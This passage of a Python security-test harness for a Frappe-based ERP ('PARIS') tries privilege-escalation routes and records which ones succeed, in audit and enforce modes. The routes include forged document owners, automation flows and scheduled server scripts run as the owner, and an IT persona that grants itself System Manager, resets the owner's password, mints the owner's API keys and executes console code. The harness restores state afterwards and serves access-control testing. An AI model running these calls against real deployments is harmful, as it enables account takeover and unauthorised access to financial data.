          f"flow {flow}; runs {run_txt(runs)}; state before {clean(before, 200)} after {clean(after, 200)}; guard rows {rows_txt(rows)[:8]}; mode {mode}")
    disable_flow(flow)
    if restore_fn:
        restore_fn()


def new_a2_2(mode):
    p = f"A2N2_{mode}"
    if not CTX.get("owner"):
        check(f"{p}_setup", "INCONCLUSIVE", "-", "setup", "no designated owner")
        return
    # 1. Automation Flow, automation_user = the owner, made by sm2 and by Administrator
    a2_flow_grant(f"{p}_AF01_sm2_automation_flow_runs_as_owner_and_creates_a_figures_grant", mode, SS["sm2"], SM2, G2, SS.get("g2"))
    a2_flow_grant(f"{p}_AF02_administrator_automation_flow_runs_as_owner_and_creates_a_figures_grant", mode, S, ADMIN, G2, SS.get("g2"))
    # 2. run_as Triggering User: the owner's own ordinary action (a ToDo, no code) fires sm2's flow, which runs as the owner
    own = login(OWNER, ua=UA_OWNER)
    a2_flow_grant(f"{p}_AF03_owner_s_ordinary_todo_fires_sm2_flow_run_as_triggering_user_figures_grant", mode, SS["sm2"], SM2, G3, SS.get("g3"),
                  run_as="Triggering User", who_triggers=own)
    # 3. owner-field forgery + run_as Document Owner
    r, td = trigger_todo(SS["sm2"], f"PA2 forged owner {TAG}")
    rf = SS["sm2"].put(f"{URL}/api/resource/ToDo/{td}", json={"owner": OWNER}, timeout=60) if td else None
    got = (sql("select owner from tabToDo where name=%s", [td]) or [{}])[0].get("owner") if td else None
    forged = got == OWNER
    check(f"{p}_OW01_sm2_sets_the_owner_field_of_his_document_to_the_designated_owner", "PROVEN" if forged else "NOT-PROVEN", SM2,
          "PUT /api/resource/ToDo/<name> {owner: <designated owner>}", f"todo {td}; PUT {tagof(rf)}; stored owner {got}; mode {mode}")
    if forged:
        fg_drop(G3)
        marker = f"PA2 docowner {secrets.token_hex(3)}"
        flow, rr = auto_flow(SS["sm2"], "docowner", "ToDo", "Doc Updated", [{"action_type": "CreateDocument", "params": json.dumps(
            {"doctype": FG, "values": fg_body(G3, "made by a Document Owner flow")})}], run_as="Document Owner", condition=f"doc.description == {marker!r}")
        since = server_now()
        ru = SS["sm2"].put(f"{URL}/api/resource/ToDo/{td}", json={"description": marker}, timeout=60) if flow else None
        runs = wait_runs(flow) if flow else []
        row = fg_row(G3)
        rows = audit_since(since, FG, G3)
        made = bool(row) and str(row.get("creation")) >= since[:19]
        check(f"{p}_AF04_sm2_forged_owner_document_fires_run_as_document_owner_figures_grant", "PROVEN" if made else ("INCONCLUSIVE" if flow and not runs else "NOT-PROVEN"), SM2,
              "Automation Flow run_as Document Owner on ToDo Doc Updated; sm2 updates the ToDo whose owner field he set to the designated owner; RQ worker",
              f"flow {flow} {tagof(rr)}; update {tagof(ru)}; runs {run_txt(runs)}; grant {(row or {}).get('name')} granted_by={(row or {}).get('granted_by')}; audit {rows_txt(rows)}; mode {mode}")
        disable_flow(flow)
        fg_drop(G3)
    # 4. the same mechanism against ENFORCED owner-only rules
    vroles = lambda: sorted(x["role"] for x in sql("select role from `tabHas Role` where parent=%s and parenttype='User'", [VICTIM]))  # noqa: E731

    def restore_victim():
        sql("delete from `tabHas Role` where parent=%s and parenttype='User' and role='Accounts Manager'", [VICTIM])
        bench("frappe.clear_cache", kwargs={"user": VICTIM})

    a2_flow_enforced(f"{p}_AF05_flow_as_owner_grants_a_role", mode, "role Accounts Manager on the victim (AC-USER-ROLES)", "User", "Doc Updated",
                     {"action_type": "SetFieldValue", "params": json.dumps({"values": {"roles": [{"role": "Sales User"}, {"role": "Accounts Manager"}]}})},
                     lambda: tagof(SS["sm2"].put(f"{URL}/api/resource/User/{VICTIM}", json={"bio": f"poc {secrets.token_hex(3)}"}, timeout=60)),
                     vroles, restore_victim, condition=f"doc.name == {VICTIM!r}")
    up = lambda: [(x["user"], x["allow"], x["for_value"]) for x in sql("select user, allow, for_value from `tabUser Permission` where user=%s", [VICTIM])]  # noqa: E731
    m1 = f"PA2 up {secrets.token_hex(3)}"
    a2_flow_enforced(f"{p}_AF06_flow_as_owner_creates_a_user_permission", mode, "User Permission for the victim (AC-USER-PERMISSION)", "ToDo", "Doc Created",
                     {"action_type": "CreateDocument", "params": json.dumps({"doctype": "User Permission", "values": {"user": VICTIM, "allow": "Company", "for_value": COMPANY}})},
                     lambda: trigger_todo(SS["sm2"], m1)[1], up, lambda: sql("delete from `tabUser Permission` where user=%s", [VICTIM]), condition=f"doc.description == {m1!r}")
    sh = lambda: [(x["share_doctype"], x["share_name"], x["write"]) for x in sql("select share_doctype, share_name, `write` from tabDocShare where user=%s and share_doctype='User'", [SM2])]  # noqa: E731
    m2 = f"PA2 share {secrets.token_hex(3)}"
    a2_flow_enforced(f"{p}_AF07_flow_as_owner_shares_the_owner_user_record_with_write", mode, "DocShare User/<owner> to sm2 with write (AC-DOCSHARE)", "ToDo", "Doc Created",
                     {"action_type": "CreateDocument", "params": json.dumps({"doctype": "DocShare", "values": {"share_doctype": "User", "share_name": OWNER, "user": SM2,
                                                                                                                "read": 1, "write": 1, "share": 1}})},
                     lambda: trigger_todo(SS["sm2"], m2)[1], sh, lambda: sql("delete from tabDocShare where user=%s and share_doctype='User'", [SM2]),
                     condition=f"doc.description == {m2!r}")
    pu = lambda: sorted(x["user"] for x in sql("select user from `tabPOS Profile User` where parent=%s", [P4]))  # noqa: E731
    cur = pu()
    a2_flow_enforced(f"{p}_AF08_flow_as_owner_lists_a_cashier_on_a_pos_profile", mode, f"POS Profile {P4} applicable_for_users + {CASH5} (AC-POS-PROFILE-ACCESS)", "POS Profile",
                     "Doc Updated", {"action_type": "SetFieldValue", "params": json.dumps({"values": {"applicable_for_users": [{"user": u, "default": 1 if u == CASH4 else 0}
                                                                                                                              for u in cur + [CASH5]]}})},
                     lambda: tagof(SS["sm2"].put(f"{URL}/api/resource/POS Profile/{P4}", json={"hide_images": int(time.time()) % 2}, timeout=60)), pu,
                     lambda: sql("delete from `tabPOS Profile User` where parent=%s and user=%s", [P4, CASH5]), condition=f"doc.name == {P4!r}")
    def ba():
        rows = sql("select name, enabled, granted_by, enabled_by, last_changed_by from `tabPARIS Branch Authority` where user=%s", [MGR4]) or \
            sql("select name, enabled, granted_by from `tabPARIS Branch Authority` where user=%s", [MGR4])
        return [tuple(x.values()) for x in rows]
    m3 = f"PA2 ba {secrets.token_hex(3)}"
    vu = (datetime.date.today() + datetime.timedelta(days=1)).isoformat()
    a2_flow_enforced(f"{p}_AF09_flow_as_owner_creates_an_enabled_branch_authority", mode, f"PARIS Branch Authority {MGR4} @ {W5} enabled", "ToDo", "Doc Created",
                     {"action_type": "CreateDocument", "params": json.dumps({"doctype": BA, "values": {"user": MGR4, "warehouse": W5, "enabled": 1, "valid_until": vu,
                                                                                                     "reason": f"TEST D-058 PoC A2new flow authority {mode} {TAG} {secrets.token_hex(3)}"}})},
                     lambda: trigger_todo(SS["sm2"], m3)[1], ba, lambda: sql("update `tabPARIS Branch Authority` set enabled=0 where user=%s", [MGR4]),
                     condition=f"doc.description == {m3!r}")
    # 5. Flow Trigger run_as the owner (the Flow LLM agent): identity only; the agent itself needs the flow server (not provisioned) and an LLM (none, no paid service)
    flow_trigger(p, mode)
    server_script_admin(p, mode)
    # 6. Server Script, Scheduler Event, by sm2
    since = server_now()
    r = SS["sm2"].post(f"{URL}/api/resource/Server Script", json={"name": f"PA2 sched {mode} {TAG}", "script_type": "Scheduler Event", "event_frequency": "Cron",
                                                                   "cron_format": "* * * * *", "disabled": 0,
                                                                   "script": "frappe.get_doc({'doctype': 'ToDo', 'description': 'PA2 server script ran as ' + frappe.session.user}).insert()"},
                       timeout=60)
    made = r.status_code < 400
    ran = []
    if made:
        time.sleep(75)
        ran = sql("select owner, description from tabToDo where description like 'PA2 server script ran as %%' and creation >= %s", [since])
        sql("update `tabServer Script` set disabled=1 where name=%s", [f"PA2 sched {mode} {TAG}"])
    sched = bench("frappe.utils.scheduler.is_scheduler_inactive")
    check(f"{p}_SS01_sm2_server_script_scheduler_event_is_created_and_runs", "PROVEN" if made and ran else ("NOT-PROVEN" if not made else "INCONCLUSIVE"), SM2,
          "POST /api/resource/Server Script (Scheduler Event, cron every minute)",
          f"{tagof(r)} {clean(r.text, 200) if r.status_code >= 400 else ''}; ran (ToDo rows) {ran}; runs as {'/'.join({x['owner'] for x in ran}) or '-'}; scheduler inactive {sched}; mode {mode}")


def server_script_admin(p, mode):
    since = server_now()
    nm = f"PA2 sched admin {mode} {TAG}"
    r = S.post(f"{URL}/api/resource/Server Script", json={"name": nm, "script_type": "Scheduler Event", "event_frequency": "Cron", "cron_format": "* * * * *", "disabled": 0,
                                                       "script": "frappe.get_doc({'doctype': 'ToDo', 'description': 'PA2 admin server script ran as ' + frappe.session.user}).insert()"}, timeout=60)
    ran = []
    if r.status_code < 400:
        time.sleep(75)
        ran = sql("select owner, description from tabToDo where description like 'PA2 admin server script ran as %%' and creation >= %s", [since])
        sql("update `tabServer Script` set disabled=1 where name=%s", [nm])
    check(f"{p}_SS02_administrator_server_script_scheduler_event_runs_as_the_owner", "PROVEN" if any(OWNER in str(x) for x in ran) else
          ("NOT-PROVEN" if r.status_code >= 400 or ran else "INCONCLUSIVE"), ADMIN, "POST /api/resource/Server Script (Scheduler Event) as Administrator",
          f"{tagof(r)} {clean(r.text, 220) if r.status_code >= 400 else ''}; ran {ran}; safe_exec enabled {bench('frappe.utils.safe_exec.is_safe_exec_enabled')}; mode {mode}")


def flow_trigger(p, mode):
    sm = SS["sm2"]
    out = {}
    try:
        prov = f"pa2prov{TAG}{mode}"
        r = sm.post(f"{URL}/api/resource/Flow Provider", json={"name": prov, "provider": "openai", "enabled": 1, "api_key": "sk-test-not-a-key", "base_url": "http://127.0.0.1:9/v1"}, timeout=60)
        out["provider"] = tagof(r)
        prov = (r.json().get("data") or {}).get("name") if r.status_code < 400 else (sql("select name from `tabFlow Provider` where provider='openai' limit 1") or [{}])[0].get("name")
        r = sm.post(f"{URL}/api/resource/Flow Model", json={"title": f"PA2 model {TAG} {mode}", "enabled": 1, "provider": prov, "model_id": "gpt-test", "context_window": 8000}, timeout=60)
        out["model"] = tagof(r) + ("" if r.status_code < 400 else " " + clean(r.text, 160))
        model = (r.json().get("data") or {}).get("name") if r.status_code < 400 else None
        r = sm.post(f"{URL}/api/resource/Flow Agent", json={"title": f"PA2 agent {TAG} {mode}", "enabled": 1, "model": model, "instructions": "TEST agent of the D-058 PoC"}, timeout=60)
        out["agent"] = tagof(r) + ("" if r.status_code < 400 else " " + clean(r.text, 160))
        agent = (r.json().get("data") or {}).get("name") if r.status_code < 400 else None
        marker = f"PA2 flowtrig {secrets.token_hex(3)}"
        r = sm.post(f"{URL}/api/resource/Flow Trigger", json={"title": f"PA2 trigger {TAG} {mode}", "enabled": 1, "agent": agent, "event": "DocType Event", "run_as": OWNER,
                                                              "target_doctype": "ToDo", "doc_event": "after_insert", "prompt_template": "TEST {{ doc.name }}"}, timeout=60)
        out["trigger"] = tagof(r) + ("" if r.status_code < 400 else " " + clean(r.text, 200))
        trig = (r.json().get("data") or {}).get("name") if r.status_code < 400 else None
        stored = sql("select name, run_as, owner, enabled from `tabFlow Trigger` where name=%s", [trig]) if trig else []
        since = server_now()
        if trig:
            trigger_todo(sm, marker)
            time.sleep(40)
        sess = sql("select name, owner, creation from `tabFlow Session` where creation >= %s", [since]) if trig else []
        runs = sql("select name, owner, status, creation from `tabFlow Run` where creation >= %s", [since]) if trig else []
        errs = sql("select name, method, owner, right(error, 600) as e, (error like '%%new_session%%') as via_new_session from `tabError Log` where creation >= %s and "
                   "(error like '%%flow%%' or method like '%%flow%%' or method like '%%Flow%%')", [since]) if trig else []
        # fire() calls frappe.set_user(run_as) BEFORE agent.run -> new_session; a failure inside new_session (no flow server) proves the run_as switch happened
        reached = any(str(x.get("via_new_session")) == "1" for x in errs)
        as_owner = any(x.get("owner") == OWNER for x in sess + runs) or (reached and bool(stored) and stored[0].get("run_as") == OWNER)
        check(f"{p}_FT01_sm2_flow_trigger_with_run_as_owner_is_accepted_and_fires_as_the_owner", "PROVEN" if as_owner else ("NOT-PROVEN" if not trig else "INCONCLUSIVE"), SM2,
              "POST Flow Provider / Flow Model / Flow Agent / Flow Trigger (run_as = designated owner); trigger POST ToDo; RQ job frappe.flow.triggers.fire",
              f"{out}; stored trigger {stored}; Flow Session rows {sess}; Flow Run rows {runs}; Error Log {[(x['method'], x['owner'], 'reached new_session=' + str(x['via_new_session']), clean([ln for ln in str(x['e']).splitlines() if 'Error' in ln or 'rror:' in ln][-2:], 300)) for x in errs if 'depth limit' not in str(x['method'])][:3]}; "
              f"owner-only action through the agent NOT TESTED (needs the flow server daemon and an LLM; none here, no paid service); mode {mode}")
        if trig:
            sql("update `tabFlow Trigger` set enabled=0 where name=%s", [trig])
    except Exception as e:  # noqa: BLE001
        check(f"{p}_FT01_sm2_flow_trigger_with_run_as_owner_is_accepted_and_fires_as_the_owner", "INCONCLUSIVE", SM2, "Flow doctypes", f"{out}; error {clean(e, 400)}; mode {mode}")


# ================================================================================================ NEW-A2-3
def new_a2_3(mode):
    p = f"A2N3_{mode}"
    it = login(ITU)
    SS["it"] = it
    if it is None:
        check(f"{p}_setup", "INCONCLUSIVE", ITU, "login", "the PARIS IT persona cannot sign in")
        return
    roles = sorted(x["role"] for x in sql("select role from `tabHas Role` where parent=%s and parenttype='User'", [ITU]))
    info(f"{p}: IT persona roles {roles}")
    tok = secrets.token_hex(3)

    def flipped_mode(m):
        now_ = bench("paris_erp.access_control.mode").strip('"')
        if now_ != m:
            set_mode(m)
            return True
        return False

    def owner_disabled_then_restore():
        v = str((sql("select enabled from tabUser where name=%s", [OWNER]) or [{}])[0].get("enabled")) == "0"
        sql("update tabUser set enabled=1 where name=%s", [OWNER])
        return v

    v_before = sorted(x["role"] for x in sql("select role from `tabHas Role` where parent=%s and parenttype='User'", [VICTIM]))

    def exists(dt, name_or_filters):
        if isinstance(name_or_filters, dict):
            w = " and ".join(f"`{k}`=%s" for k in name_or_filters)
            return bool(sql(f"select name from `tab{dt}` where {w} limit 1", list(name_or_filters.values())))
        return bool(sql(f"select name from `tab{dt}` where name=%s", [name_or_filters]))

    attacks = [
        ("IT01_property_setter_on_user_doctype", lambda: it.post(f"{URL}/api/resource/Property Setter", json={
            "doctype_or_field": "DocField", "doc_type": "User", "field_name": "roles", "property": "read_only", "value": "1", "property_type": "Check"}, timeout=60),
         lambda: exists("Property Setter", {"doc_type": "User", "field_name": "roles", "property": "read_only"})),
        ("IT02_client_script", lambda: it.post(f"{URL}/api/resource/Client Script", json={"name": f"PA2 cs {tok}", "dt": "User", "view": "Form", "enabled": 1,
                                                                                         "script": "frappe.ui.form.on('User', {refresh(){}})"}, timeout=60),
         lambda: exists("Client Script", f"PA2 cs {tok}")),
        ("IT03_server_script", lambda: it.post(f"{URL}/api/resource/Server Script", json={"name": f"PA2 ss {tok}", "script_type": "API", "api_method": f"pa2_{tok}",
                                                                                         "script": "frappe.response['x'] = frappe.session.user"}, timeout=60),
         lambda: exists("Server Script", f"PA2 ss {tok}")),
        ("IT04_print_format_jinja_reading_gl", lambda: it.post(f"{URL}/api/resource/Print Format", json={
            "name": f"PA2 pf {tok}", "doc_type": "Sales Invoice", "print_format_type": "Jinja", "custom_format": 1, "standard": "No",
            "html": "{{ frappe.db.sql('select sum(debit) from `tabGL Entry`') }}"}, timeout=60), lambda: exists("Print Format", f"PA2 pf {tok}")),
        ("IT05_notification", lambda: it.post(f"{URL}/api/resource/Notification", json={"name": f"PA2 nt {tok}", "subject": "x", "document_type": "ToDo", "event": "New",
                                                                                       "channel": "System Notification", "message": "{{ doc.name }}"}, timeout=60),
         lambda: exists("Notification", f"PA2 nt {tok}")),
        ("IT06_webhook", lambda: it.post(f"{URL}/api/resource/Webhook", json={"webhook_doctype": "Sales Invoice", "webhook_docevent": "on_submit",
                                                                             "request_url": "http://127.0.0.1:9/x", "request_method": "POST"}, timeout=60),
         lambda: exists("Webhook", {"request_url": "http://127.0.0.1:9/x"})),
        ("IT07_custom_html_block", lambda: it.post(f"{URL}/api/resource/Custom HTML Block", json={"name": f"PA2 hb {tok}", "html": "<b>x</b>", "script": "console.log(1)",
                                                                                                 "private": 0}, timeout=60),
         lambda: exists("Custom HTML Block", f"PA2 hb {tok}")),
        ("IT08_paris_settings_guard_mode_flipped", lambda: it.put(SETTINGS, json={"access_guard_mode": "enforce" if mode == "audit" else "audit",
                                                                                 "limit_change_reason": f"TEST IT {tok}"}, timeout=60),
         lambda: flipped_mode(mode)),
        ("IT09_owner_account_disabled", lambda: it.put(f"{URL}/api/resource/User/{OWNER}", json={"enabled": 0}, timeout=60), owner_disabled_then_restore),
        ("IT10_owner_password_set", lambda: it.put(f"{URL}/api/resource/User/{OWNER}", json={"new_password": "Pa2-" + secrets.token_hex(8) + "-Zz9!"}, timeout=60),
         lambda: login(OWNER) is None),
        ("IT11_company_figures_get_count_sales_invoice", lambda: it.post(f"{URL}{M}frappe.client.get_count", data={"doctype": "Sales Invoice"}, timeout=60), None),
        ("IT12_company_figures_report_general_ledger", lambda: it.post(f"{URL}{M}frappe.desk.query_report.run", data={"report_name": "General Ledger", "filters": json.dumps(
            {"company": COMPANY, "from_date": today, "to_date": today, "group_by": "Group by Voucher (Consolidated)"})}, timeout=120), None),
        ("IT13_user_permission_for_itself", lambda: it.post(f"{URL}/api/resource/User Permission", json={"user": ITU, "allow": "Company", "for_value": COMPANY}, timeout=60),
         lambda: exists("User Permission", {"user": ITU})),
        ("IT14_role_grant_to_victim", lambda: it.put(f"{URL}/api/resource/User/{VICTIM}", json={"roles": [{"role": "Sales User"}, {"role": "Accounts Manager"}]}, timeout=60),
         lambda: "Accounts Manager" in [x["role"] for x in sql("select role from `tabHas Role` where parent=%s", [VICTIM])]),
        ("IT15_role_grant_system_manager_to_itself", lambda: it.put(f"{URL}/api/resource/User/{ITU}", json={"roles": [{"role": "PARIS IT"}, {"role": "System Manager"}]}, timeout=60),
         lambda: "System Manager" in [x["role"] for x in sql("select role from `tabHas Role` where parent=%s", [ITU])]),
        ("IT16_pos_profile_lists_itself_as_cashier", lambda: it.put(f"{URL}/api/resource/POS Profile/{P4}", json={"applicable_for_users": [
            {"user": u} for u in sorted(x["user"] for x in sql("select user from `tabPOS Profile User` where parent=%s", [P4]))] + [{"user": CASH5}]}, timeout=60),
         lambda: exists("POS Profile User", {"parent": P4, "user": CASH5})),
        ("IT17_pos_profile_non_allow_listed_field_allow_rate_change", lambda: it.put(f"{URL}/api/resource/POS Profile/{P4}", json={"allow_rate_change": 1}, timeout=60),
         lambda: str((sql("select allow_rate_change from `tabPOS Profile` where name=%s", [P4]) or [{}])[0].get("allow_rate_change")) == "1"),
        ("IT18_docshare_owner_user_record_write", lambda: it.post(f"{URL}/api/resource/DocShare", json={"share_doctype": "User", "share_name": OWNER, "user": ITU,
                                                                                                       "read": 1, "write": 1}, timeout=60),
         lambda: exists("DocShare", {"share_doctype": "User", "share_name": OWNER, "user": ITU})),
        ("IT19_recorder_start", lambda: it.post(f"{URL}{M}frappe.recorder.start", timeout=60), None),
        ("IT20_system_console_execute_code", lambda: it.post(f"{URL}{M}frappe.desk.doctype.system_console.system_console.execute_code", data={
            "doc": json.dumps({"doctype": "System Console", "console": "print(frappe.session.user)", "type": "Python"})}, timeout=60), None),
        ("IT21_rq_job_list", lambda: it.get(f"{URL}/api/resource/RQ Job?limit_page_length=5", timeout=60), None),
        ("IT22_data_import_of_users", lambda: it.post(f"{URL}/api/resource/Data Import", json={"reference_doctype": "User", "import_type": "Insert New Records"}, timeout=60),
         lambda: exists("Data Import", {"reference_doctype": "User", "owner": ITU})),
        ("IT23_api_keys_for_itself", lambda: it.post(f"{URL}{M}frappe.core.doctype.user.user.generate_keys", data={"user": ITU}, timeout=60),
         lambda: bool((sql("select api_key from tabUser where name=%s", [ITU]) or [{}])[0].get("api_key"))),
        ("IT24_api_keys_for_the_owner", lambda: it.post(f"{URL}{M}frappe.core.doctype.user.user.generate_keys", data={"user": OWNER}, timeout=60),
         lambda: bool((sql("select api_key from tabUser where name=%s", [OWNER]) or [{}])[0].get("api_key"))),
        ("IT25_figures_grant", lambda: fg_create(it, G1, "IT persona"), lambda: bool(fg_row(G1))),
        ("IT26_automation_flow_as_owner", lambda: auto_flow(it, "it", "ToDo", "Doc Created", [{"action_type": "CreateDocument", "params": json.dumps(
            {"doctype": FG, "values": fg_body(G1, "IT flow")})}], automation_user=OWNER)[1], lambda: exists("Automation Flow", {"owner": ITU})),
        ("IT27_scheduled_job_type_execute_now", lambda: it.post(f"{URL}{M}frappe.core.doctype.scheduled_job_type.scheduled_job_type.execute_event", data={
            "doc": json.dumps({"doctype": "Scheduled Job Type", "name": (sql("select name from `tabScheduled Job Type` limit 1") or [{}])[0].get("name")})}, timeout=60), None),
        ("IT28_error_log_read_design_allows", lambda: it.get(f"{URL}/api/resource/Error Log?limit_page_length=3&fields=%5B%22name%22%5D", timeout=60), None),
    ]
    for cid, fn, state in attacks:
        try:
            r = fn()
            ok = r is not None and r.status_code < 400
            st = None
            if state is not None:
                try:
                    st = bool(state())
                except Exception as e:  # noqa: BLE001
                    st = f"state error {clean(e, 80)}"
            if state is None:
                proven = ok
            else:
                proven = ok and st is True
            body = clean(r.text, 220) if r is not None else ""
            check(f"{p}_{cid}", "PROVEN" if proven else "NOT-PROVEN", ITU, clean(getattr(r.request, "method", "") + " " + unquote(urlsplit(r.request.url).path), 160) if r is not None else "-",
                  f"{tagof(r)}; state changed {st}; answer {body if not ok or cid in ('IT11_company_figures_get_count_sales_invoice', 'IT20_system_console_execute_code', 'IT21_rq_job_list', 'IT28_error_log_read_design_allows') else ''}; mode {mode}")
        except Exception as e:  # noqa: BLE001
            check(f"{p}_{cid}", "INCONCLUSIVE", ITU, "-", f"error {clean(e, 300)}; mode {mode}")
    # cleanup of anything the persona managed to make (harness, bench)
    sql("delete from `tabHas Role` where parent=%s and parenttype='User' and role='Accounts Manager'", [VICTIM])
    sql("delete from `tabHas Role` where parent=%s and parenttype='User' and role='System Manager'", [ITU])
    sql("delete from `tabUser Permission` where user=%s", [ITU])
    sql("delete from tabDocShare where user=%s", [ITU])
    sql("delete from `tabPOS Profile User` where parent=%s and user=%s", [P4, CASH5])
    sql("update `tabPOS Profile` set allow_rate_change=0 where name=%s", [P4])
    sql("update tabUser set enabled=1 where name=%s", [OWNER])
    bench("frappe.utils.password.update_password", args=[OWNER, PW])      # IT10 may have changed it
    sql("update `tabAutomation Flow` set enabled=0 where owner=%s", [ITU])
    fg_drop(G1)
    bench("frappe.clear_cache")
    info(f"{p}: victim roles before {v_before}")


# ================================================================================================ main
def main():
    try:
        setup()
    except Exception:  # noqa: BLE001
        info("setup crashed: " + clean(traceback.format_exc(), 1500))
    sections = [s for s in (os.environ.get("POC_SECTIONS") or "a21,a22,a23").split(",") if s]
    for mode in ("audit", "enforce"):
        got = set_mode(mode)
        print(f"INFO paris_poc_a2new [{LABEL}] ===== phase {mode}: guard reads {got}, owner {designated_owner()!r} =====", flush=True)
        for key, fn in (("a21", new_a2_1), ("a22", new_a2_2), ("a23", new_a2_3)):
            if key not in sections:
                continue
            try:
                fn(mode)
            except Exception:  # noqa: BLE001
                check(f"{key.upper()}_{mode}_crashed", "INCONCLUSIVE", "-", fn.__name__, clean(traceback.format_exc(), 1500))
    set_mode("enforce")
    try:
        time.sleep(30)
        seals = sealed(SEEN_ROWS)
        missing = sorted(SEEN_ROWS - set(seals))
        info(f"seal status at the end of the run: {len(seals)} of {len(SEEN_ROWS)} PoC audit rows sealed; not sealed {missing[:40]}")
    except Exception as e:  # noqa: BLE001
        info(f"final seal read failed: {clean(e, 200)}")
    print(f"RESULT paris_poc_a2new [{LABEL}] proven={COUNT['PROVEN']} not_proven={COUNT['NOT-PROVEN']} inconclusive={COUNT['INCONCLUSIVE']}", flush=True)


if __name__ == "__main__":
    main()
